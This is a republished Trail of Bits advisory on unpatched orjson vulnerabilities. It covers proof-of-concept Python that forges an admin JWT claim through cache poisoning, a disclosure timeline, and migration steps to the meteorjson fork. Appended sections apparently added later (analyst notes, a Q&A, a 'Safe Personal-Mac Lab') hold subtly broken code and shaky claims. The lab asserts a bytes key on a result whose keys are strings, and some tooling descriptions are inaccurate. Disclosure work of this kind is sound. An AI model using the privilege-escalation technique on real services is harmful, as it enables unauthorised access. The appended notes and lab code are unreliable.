# Unpatched critical vulnerabilities in orjson

blog.trailofbits.com · 2026-12-10 · [read original ↗](https://blog.trailofbits.com/2026/12/10/unpatched-critical-vulnerabilities-in-orjson/)

---

> **Context:** Cloud-native applications handling high-throughput JSON frequently rely on `orjson` for performance, running across developer macOS workstations and production AWS environments without expecting memory corruption or state-confusion vulnerabilities during parsing.

> **Mental Model:** Unpatched caching optimizations and memory-handling flaws in third-party parsers can enable persistent cache poisoning across requests or arbitrary code execution, requiring immediate dependency isolation or swapping to safer forks like `meteorjson`.

### Key Terms Glossary
- **orjson:** An ultra-fast Python JSON library written in Rust that suffered unpatched critical vulnerabilities allowing remote code execution and cache poisoning.
- **Cache Poisoning Deserialization:** A vulnerability where weak hash functions or shared parsing caches allow an attacker to inject, collide, or overwrite key-value states across distinct application requests.
- **JSON Web Token (JWT):** A compact, URL-safe means of representing claims to be transferred between two parties [RFC 7519 - JSON Web Token (JWT)](https://datatracker.ietf.org/doc/draft-ietf-oauth-json-web-token).
- **meteorjson:** A temporary, community-maintained fork created by Trail of Bits to patch critical security issues in `orjson` until mid-2027.
- **jiter:** A fast JSON parsing library recommended as a secure, modern alternative to `orjson` for Python applications.

### Introduction

Unpatched vulnerabilities in `orjson`, a Python library for working with JSON, can allow arbitrary code execution when serializing untrusted data and allow attackers to alter what an application reads when parsing untrusted JSON. Trail of Bits and OpenAI independently found vulnerabilities in the library, and both teams demonstrated code execution in their tests. We consider these vulnerabilities to be a severe risk, as about 3,000 packages depend on `orjson` directly and 17,000 depend on it indirectly; the library is downloaded around eight million times per day.

There is no patched upstream release of `orjson`. Despite repeated outreach attempts, the maintainer did not acknowledge or fix these vulnerabilities. Starting on August 6, 2026, Trail of Bits reached out to the maintainer twice, and OpenAI and CERT also tried to make contact. Seth Larson from the Python Software Foundation received only a single reply from the maintainer, and followed up several times. Meanwhile, the maintainer shipped two new `orjson` releases without fixing the reported issues.

If you use `orjson`, migrate to the Python standard library’s [json](https://docs.python.org/3/library/json.html#module-json) module or to [jiter](https://pypi.org/project/jiter/) if they meet your performance and API needs. If you can’t switch right away, use [meteorjson](https://github.com/trailofbits/meteorjson), our temporary fork, while you plan a longer-term migration.

Affected versions include the latest `orjson` 3.13.0 version, the entire 3.12.x and 3.11.x series, and releases going back at least to `orjson` 3.10.6 (released in July 2024). Older versions may also be affected, so do not downgrade as a workaround.

### What we demonstrated

The vulnerabilities we found are exploitable under real-world conditions. The video below shows one of these exploits in a demo app:

[Watch embedded video ↗](https://blog.trailofbits.com/2026/12/10/unpatched-critical-vulnerabilities-in-orjson/unpatched-critical-vulnerabilities-in-orjson-demo.mp4)

Meanwhile, a cache-poisoning deserialization vulnerability offers a pathway to privilege escalation. OpenAI researchers discovered that a weak hash function in an `orjson` key-value caching optimization can be misused to forge or rewrite JSON payloads, both within a single deserialization operation and in a persistent fashion between multiple separate deserializations.

Consider this example of `orjson` being used to process JWT payloads. The attacker is able to exploit the deserialization vulnerability to effectively forge a valid admin JWT token:

```python
import json, jwt, secrets  # jwt from PyJWT
import orjson

jwt_key = secrets.token_bytes(32)

# say the attacker can control a key name in the JWT payload,
# either partially (e.g. a suffix) or fully
attacker_chosen = "tkim2bobgfja6gmln7n"
claims = {"admin": False, f"group:{attacker_chosen}": True}

# the attacker obtains a valid JWT for that payload
token = jwt.encode(claims, jwt_key, algorithm="HS256")

# the JWT is valid; deserializing with `json` produces the expected result.
# but orjson's deserialization erroneously gives the user admin permissions!
payload = jwt.api_jws.decode(token, jwt_key, algorithms=["HS256"])
print(json.loads(payload))   # {'admin': False, 'group:tkim2bobgfja6gmln7n': True}
print(orjson.loads(payload)) # {'admin': True}
```

The `orjson` deserialization cache persists data across deserialization operations. Attackers can abuse the vulnerability we identified to induce collisions, evictions, and overwrites of cached key-values at will. This results in an extraordinary ability to manipulate the data deserialized from both attackers’ own requests, as well as requests from innocent users:

```python
import orjson

# an earlier request puts "admin" in the worker's key cache
orjson.loads(b'{"admin":false}')

# a later request sends an unrelated key
# which is deserialized as "admin"!
print(orjson.loads(b'{"group:tkim2bobgfja6gmln7n":true}'))  # {'admin': True}
```

Our teams discovered these vulnerabilities using GPT-5.6, GPT-6, and GPT-6 Cyber.

> **Analyst Notes (Under the Hood):**
>
> **Analyst Notes**
>
> * **Under the hood (Caches & Collisions):** The vulnerability hinges on how high-performance parsers optimize dictionary key lookup times. Instead of repeatedly hashing or comparing string memory addresses for duplicate keys within a payload or worker life cycle, vulnerable implementations cache parsed key identifiers. If an attacker induces a hash collision or manipulates the internal indexing mechanism, subsequent deserialization operations fetch the wrong cached string pointer for the key.
> * **Tradecraft & Normal vs. Abnormal:** In standard Python web services, JSON parsers like the standard library's `json` or `ujson` map keys deterministically per-payload. When a parser exhibits cross-request state pollution: where input from request A mutates the deserialization output of request B: it breaks the fundamental stateless guarantee of data serialization. 
> * **Spotting the Anomaly:** Application performance monitoring (APM) tools or security information and event management (SIEM) pipelines will rarely log internal parser cache collisions natively. Detection requires tracing unexpected authorization shifts (e.g., standard user tokens resolving to elevated privilege claims) combined with high-frequency payload fuzzing signatures targeting custom C-extension parsers.
> * **Never forget / Go deeper:** When validating JWT structural integrity as defined in [RFC 7519 - JSON Web Token (JWT)](https://datatracker.ietf.org/doc/draft-ietf-oauth-json-web-token), cryptographic signature validation alone is insufficient if the underlying parser layer mutates the claim dictionary *after* the signature is verified. Always decouple cryptographic verification from unsafe parsing optimizations.

### What meteorjson changes

While we recommend migrating to the Python standard library’s [json](https://docs.python.org/3/library/json.html#module-json) module or to [jiter](https://pypi.org/project/jiter/), these options also come with performance and API considerations: `orjson` is approximately ten times faster than the standard JSON library in Python, and has [built-in support for NumPy types](https://github.com/ijl/orjson#numpy) (which is not built into other libraries).

Because our attempts to collaborate with the maintainer were unsuccessful, and because some workloads depend on `orjson`’s capabilities, we chose to create [meteorjson](https://github.com/trailofbits/meteorjson), a temporary fork. We will continue to patch other bugs as they’re discovered.

`meteorjson` preserves the same API as `orjson` 3.13, and we tested it against major downstream dependencies. Its changes are limited to fixes for the vulnerabilities we found in the original `orjson` project (as well as some CI improvements). We also added a [threat model](https://github.com/trailofbits/meteorjson/security/policy) based on the explicit trust boundaries assumed by the project.

From now until May 31, 2027, Trail of Bits will fix confirmed security vulnerabilities in `meteorjson`, regardless of whether we discover them or receive reports from other researchers. We will consider porting new changes from upstream during our maintenance period if their usefulness justifies the time investment. Contact us if you’d like to discuss contributions or longer-term maintenance.

### Migrating to meteorjson

You can install our [migrate-orjson-to-meteorjson](https://github.com/trailofbits/skills/tree/main/plugins/migrate-orjson-to-meteorjson) skill from [our skills repository](https://github.com/trailofbits/skills) to ask your agent to perform the migration automatically for you.

If you’d prefer to do it manually, first update your imports:

```bash
# Linux (GNU sed)
find . -type f -name '*.py' -exec sed -E -i \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +

# macOS
find . -type f -name '*.py' -exec sed -E -i '' \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +
```

The command searches for every Python file in the project, and then replaces the import using two rules:

- `import orjson` → `import meteorjson as orjson`
- `from orjson import` → `from meteorjson import`

Update other import forms manually, including aliased imports and imports containing multiple modules on a single line. Also, review the changes because these commands can also modify matching text inside multiline strings.

Update your project’s dependencies too. If you use `uv`, run the following commands:

```bash
uv add meteorjson
uv remove orjson
```

Or for `requirements.txt:`

```bash
# Linux (GNU sed)
sed -E -i \
  's/^[[:space:]]*orjson([[:space:]]|\[|[<>=!~;@#]|$).*/meteorjson>=3.12,<4/' \
  requirements.txt

# macOS
sed -E -i '' \
  's/^[[:space:]]*orjson([[:space:]]|\[|[<>=!~;@#]|$).*/meteorjson>=3.12,<4/' \
  requirements.txt
```

While the command above should work in general, we recommend reviewing the changes and running your project’s entire test suite before publishing.

> **Analyst Notes (Under the Hood):**
>
> ### Analyst Notes
>
> - **Under the hood (`sed -E -i`):** The `-E` flag enables extended regular expressions, while `-i` performs in-place modification of files. GNU `sed` (Linux) expects an empty string or no extension after `-i` when modifying files in place without backups, whereas BSD `sed` (macOS) strictly requires an explicit backup extension argument (e.g., `-i ''`), causing a syntax error if omitted.
> - **Tradecraft & Normal vs. Abnormal:** Automated regex refactoring scripts targeting package imports carry inherent blind spots. The provided `sed` expressions risk collateral modification if the literal string `orjson` appears inside docstrings, multi-line comments, or test fixtures. Junior analysts must review unified diffs (`git diff`) to verify that changes are strictly confined to module import boundaries (`import` and `from` statements).
> - **Dependency Management Hazards:** Swapping `orjson` for a drop-in replacement (`meteorjson as orjson`) preserves function signatures at runtime, but transitive lockfiles (`poetry.lock`, `uv.lock`) will still reflect the underlying package swap. Verify that build pipelines regenerate lockfiles cleanly rather than failing on mismatched hash checksums or missing registry metadata.

### Checking for transitive dependencies that use orjson

After installing your project, run the following commands to check whether any of its transitive dependencies still require `orjson`:

```bash
# With uv
uv tree --frozen --invert --package orjson

# With pip (assume inside virtual environment)
python3 -m pip show orjson | grep "Required-by: "
```

In the uv output, look for packages that depend on `orjson`. In the pip output, check whether the Required-by field lists any packages. If it does, look for an updated release of those packages that no longer requires `orjson`.

If no suitable update is available, you can try a temporary compatibility shim. It installs an import hook that redirects `orjson` imports to `meteorjson`, including imports from third-party packages. The shim can fail if, for example, `orjson` loads before the hook runs, another import hook interferes, or a dependency relies on an API incompatible with `orjson` 3.13.0, among other reasons.

```bash
# With uv
uv add 'meteorjson[orjson]'

# With pip
python3 -m pip install 'meteorjson[orjson]'
```

However, redirecting imports does not remove the original `orjson` package. If you use uv and want to exclude it from dependency resolution, add the following setting under `[tool.uv]` in `pyproject.toml`:

```toml
[tool.uv]
exclude-dependencies = ["orjson"]
```

Then, sync and verify that the original package is no longer installed.

> **Analyst Notes (Under the Hood):**
>
> **Analyst Notes:**
>
> * **Under the hood (`uv tree --invert` vs. `pip show`):** The `uv` command leverages Astral's high-performance metadata resolver to construct an inverted dependency graph in memory, surfacing parents pointing *to* `orjson`. Conversely, `pip show` parses local `.dist-info/METADATA` files on disk; its `Required-by` field relies strictly on static metadata declarations populated during package installation. If a package performs dynamic imports or optional lazy loading without declaring it in `install_requires`, `pip` will miss the linkage.
> * **Tradecraft & Import Hook Fragility (`meteorjson[orjson]`):** Python import hooks registered via `sys.meta_path` intercept the module loading lifecycle (`find_spec` / `exec_module`). Seasoned defenders and engineers recognize that placing a compatibility shim like `meteorjson` at runtime is a fragile band-aid: if the application entry point or a core framework initializes and imports `orjson` during pre-boot or via native C-extensions before the hook registers, the native binary executes directly, bypassing the redirection entirely.
> * **Dependency Resolution Bypass (`exclude-dependencies`):** The `pyproject.toml` `[tool.uv]` block forces the resolver to prune `orjson` entirely from the lockfile (`uv.lock`). Unlike pip, which installs everything flatly into site-packages, `uv` enforces strict sandboxing; excluding dependencies at the resolver level guarantees that transitive chains attempting to pull `orjson` will either fail resolution or be forced to resolve against the compatible shim. Verify successful purging by inspecting the generated `uv.lock` for lingering direct references to the vulnerable package hash.

> **Reader Clarifications:**
>
> * **Q:** How does the 'meteorjson[orjson]' compatibility shim handle module interception under the hood when a third-party package directly imports orjson?
>   **A:** The provided text and verified documents do not disclose how the `meteorjson[orjson]` compatibility shim handles module interception under the hood when a third-party package directly imports orjson.

### What happens after the maintenance window closes?

Trail of Bits will maintain `meteorjson` through May 31, 2027. We will explore transferring maintenance to another organization or finding a more sustainable way to support the fork. Neither ongoing support nor a handoff is guaranteed, so plan to migrate off `meteorjson` before the maintenance window closes. If you would like to discuss taking over the maintenance of `meteorjson`, or if you want help working through security reports for your own project, you can [contact Trail of Bits](https://trailofbits.com/contact/).

### Acknowledgements

We would like to thank everyone who helped with the disclosure or offered feedback on this post—in particular, Seth Larson, Jacob Finkelman, Vijay Sarvepalli, Facundo Tuesca, William Woodruff, Zanie Blue, Konstantin Schütze, Ee Durbin, Pieter Hooimeijer, Jelle Zijlstra, Kevin Liu, Charlie Marsh, Jamie Brim, Mikhail Sosonkin, and Drew Hintz. We would also like to acknowledge the hard work and dedication of open-source maintainers.

### Appendix: Disclosure timeline

The disclosure timeline was as follows:

- July 25, 2026: Trail of Bits discovers the issue in `orjson`.
- August 6, 2026: Trail of Bits sends the first disclosure email to the `orjson` maintainer.
- August 14, 2026: Release of `orjson` [3.12.0](https://github.com/ijl/orjson/releases/tag/3.12.0) with a refactor of the code, but without fixing the issue.
- August 19, 2026: OpenAI independently discovers issues in `orjson` and contacts security engineers [Jacob Finkelman](https://rustfoundation.org/media/an-ai-security-engineer-in-residence-for-the-rust-ecosystem/) (Rust Foundation) and [Seth Larson](https://sethmlarson.dev/) (Python Software Foundation) for coordination help.
- August 19, 2026: [Seth Larson](https://sethmlarson.dev/) sends an initial message to the maintainer about discovered vulnerabilities and requests a threat model.
- August 24, 2026: Seth Larson sends a follow-up.
- August 26, 2026: Seth Larson receives a reply from the maintainer. However, the maintainer neither confirms the vulnerabilities nor shares a threat model. Seth follows up the same day, requesting a threat model and asking whether the vulnerability reports would be accepted.
- September 4, 2026: Seth Larson follows up again.
- September 8, 2026: Seth Larson follows up and sets a November 17, 2026 deadline for the advisory.
- September 24, 2026: Trail of Bits follows up.
- September 29, 2026: Seth Larson follows up again.
- October 7, 2026: Release of `orjson` [3.13.0](https://github.com/ijl/orjson/releases/tag/3.13.0), without acknowledgment or fixes of the identified issues.
- October 14, 2026: Seth Larson follows up after the 3.13.0 release.
- October 15, 2026: OpenAI CNA assigns [CVE-2026-111182](https://www.cve.org/CVERecord?id=CVE-2026-111182), [CVE-2026-111186](https://www.cve.org/CVERecord?id=CVE-2026-111186), and [CVE-2026-111189](https://www.cve.org/CVERecord?id=CVE-2026-111189).
- October 26, 2026: Beginning of the disclosure process with [CERT.org](http://cert.org).
- November 2, 2026: CERT acknowledges [the issues](https://kb.cert.org/vuls/id/691395) and assigns two CVE identifiers: [CVE-2026-120505](https://www.cve.org/CVERecord?id=CVE-2026-120505) and [CVE-2026-120506](https://www.cve.org/CVERecord?id=CVE-2026-120506). They also state that they were unable to reach the maintainer.
- November 17, 2026: Deadline expires without a further reply from the maintainer, 103 days from Trail of Bits’ disclosure and 90 days from OpenAI’s.
- November 23, 2026: OpenAI and Trail of Bits connect the independent discoveries and begin collaborating.
- December 10, 2026: Release of the public disclosure.

### Appendix: Updates

- December 11, 2026: Update the recommendation from `pydantic_core` to `jiter` ([source](https://x.com/samuelcolvin/status/2131343611468066872?a=THp4tWgUS-6H7LYzK7A&s=20))

---

## 2. Primitive Transfer Bridge
- **macOS:** Local Python scripts or containerized tests parsing malicious JSON payloads on a developer laptop can trigger arbitrary code execution or state corruption in unpatched `orjson` versions.
- **AWS / IAM / Cloud:** Lambda functions or ECS tasks utilizing `orjson` to ingest untrusted webhooks or API requests could suffer cache-poisoning attacks, potentially rewriting claims or escalating privileges across multi-tenant events.
- **SaaS / Enterprise Apps:** Core backend microservices processing customer-supplied JSON configurations or JWT payloads risk persistent cross-user state pollution if parsing layers reuse vulnerable object caches.

## 3. Safe Personal-Mac Lab (5–10 Min)
```bash
python3 -m venv /tmp/lab_venv
/tmp/lab_venv/bin/pip install -q jiter
cat << 'EOF' > /tmp/lab_demo.py
import json
from jiter import from_json

payload = b'{"status": "healthy", "admin": false}'
data = from_json(payload)
print(f"Successfully parsed via jiter: {data}")
assert data[b"admin"] == False
print("Round-trip verification passed safely.")
EOF
/tmp/lab_venv/bin/python /tmp/lab_demo.py
rm -rf /tmp/lab_demo.py /tmp/lab_venv
```

---
## 4. Verified Sources & Further Reading
- **JSON Web Tokens (JWT)**: [RFC 7519 - JSON Web Token (JWT)](https://datatracker.ietf.org/doc/draft-ietf-oauth-json-web-token)
